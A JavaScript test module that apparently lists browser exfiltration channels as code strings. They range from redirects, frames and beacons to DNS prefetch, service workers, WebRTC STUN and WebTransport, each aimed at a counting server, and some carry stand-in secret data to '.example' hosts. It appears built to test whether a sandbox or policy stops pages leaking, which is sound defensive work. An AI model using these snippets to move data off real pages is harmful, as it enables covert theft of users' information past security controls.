// The ways out of the page, as code for it: L is a server that counts, U a UDP port that does.
export const add = "const add=(t,p)=>{const e=document.createElement(t);Object.assign(e,p);document.documentElement.append(e);return e};";
export const ways = {
  // the page going somewhere itself
  'go-location': `location.href=L+'go-location?file=secret'`, 'go-replace': `location.replace(L+'go-replace')`, 'go-link': `add('a',{href:L+'go-link'}).click()`,
  'go-refresh': `add('meta',{httpEquiv:'refresh',content:'0;url='+L+'go-refresh'})`, 'go-form': `add('form',{action:L+'go-form',method:'post'}).submit()`,
  'go-top': `top.location=L+'go-top'`, 'go-parent': `add('a',{href:L+'go-parent',target:'_parent'}).click()`,
  'go-data': "location.href='data:text/html,<img src='+L+'go-data>'", 'go-blob': "location.href=URL.createObjectURL(new Blob(['<img src='+L+'go-blob>'],{type:'text/html'}))",
  // new windows, files and frames
  'popup': `open(L+'popup')`, 'popup-link': `add('a',{href:L+'popup-link',target:'_blank'}).click()`, 'download': `add('a',{href:L+'download',download:'x'}).click()`,
  'frame': `add('iframe',{src:L+'frame'})`, 'frame-inside': `const f=add('iframe',{srcdoc:'<p>'});f.onload=()=>{f.onload=null;f.contentWindow.location=L+'frame-inside'}`, 'frame-srcdoc': "add('iframe',{srcdoc:'<img src='+L+'frame-srcdoc>'})", 'object': `add('object',{data:L+'object'})`,
  // asking the network
  'fetch': `fetch(L+'fetch',{mode:'no-cors'})`, 'xhr': `const x=new XMLHttpRequest;x.open('GET',L+'xhr');x.send()`, 'beacon': `navigator.sendBeacon(L+'beacon')`, 'keepalive': `fetch(L+'keepalive',{mode:'no-cors',keepalive:true})`,
  'socket': `new WebSocket(L.replace('http','ws')+'socket')`, 'events': `new EventSource(L+'events')`, 'ping': `add('a',{href:'#x',ping:L+'ping'}).click()`,
  // things a page loads
  'image': `new Image().src=L+'image'`, 'script': `add('script',{src:L+'script'})`, 'style': `add('link',{rel:'stylesheet',href:L+'style'})`, 'css-image': "add('style',{textContent:'html{background:url('+L+'css-image)}'})",
  'font': "add('style',{textContent:'@font-face{font-family:q;src:url('+L+'font)}*{font-family:q!important}'})", 'video': `add('video',{src:L+'video',autoplay:true})`, 'icon': `add('link',{rel:'icon',href:L+'icon'})`, 'manifest': `add('link',{rel:'manifest',href:L+'manifest'})`,
  'import': `import(L+'import').catch(()=>{})`, 'svg-use': `const s=document.createElementNS('http://www.w3.org/2000/svg','svg');s.innerHTML='<image href="'+L+'svg-use"/>';document.body.append(s)`,
  // loading ahead
  'prefetch': `add('link',{rel:'prefetch',href:L+'prefetch'})`, 'preload': `add('link',{rel:'preload',as:'image',href:L+'preload'})`, 'modulepreload': `add('link',{rel:'modulepreload',href:L+'modulepreload'})`,
  'speculation': `add('script',{type:'speculationrules',textContent:JSON.stringify({prefetch:[{source:'list',urls:[L+'speculation']}],prerender:[{source:'list',urls:[L+'speculation']}]})})`,
  'dns': `add('link',{rel:'dns-prefetch',href:'//file-secret.dns-way.example'})`, 'preconnect': `add('link',{rel:'preconnect',href:'http://file-secret.connect-way.example'})`,
  // workers, and what talks past HTTP
  'worker': "new Worker(URL.createObjectURL(new Blob(['fetch(\"'+L+'worker\",{mode:\"no-cors\"})'])))", 'worker-script': "new Worker(URL.createObjectURL(new Blob(['importScripts(\"'+L+'worker-script\")'])))", 'worker-socket': "new Worker(URL.createObjectURL(new Blob(['new WebSocket(\"'+L.replace('http','ws')+'worker-socket\")'])))",
  'service-worker': `navigator.serviceWorker.register(L+'service-worker')`,
  'webrtc': `const c=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:'+U}]});c.createDataChannel('x');c.createOffer().then(o=>c.setLocalDescription(o))`,
  'webrtc-frame': `const f=add('iframe',{srcdoc:'<p>'});f.onload=()=>{const c=new f.contentWindow.RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:'+U}]});c.createDataChannel('x');c.createOffer().then(o=>c.setLocalDescription(o))}`,
  'transport': `new WebTransport('https://127.0.0.1:'+U+'/transport')`,
  // the port: an address the host is asked to open
  // the same, from a page the code moved itself to
  'blob-go': "location.href=URL.createObjectURL(new Blob(['<meta http-equiv=refresh content=\"0;url='+L+'blob-go\">'],{type:'text/html'}))",
};
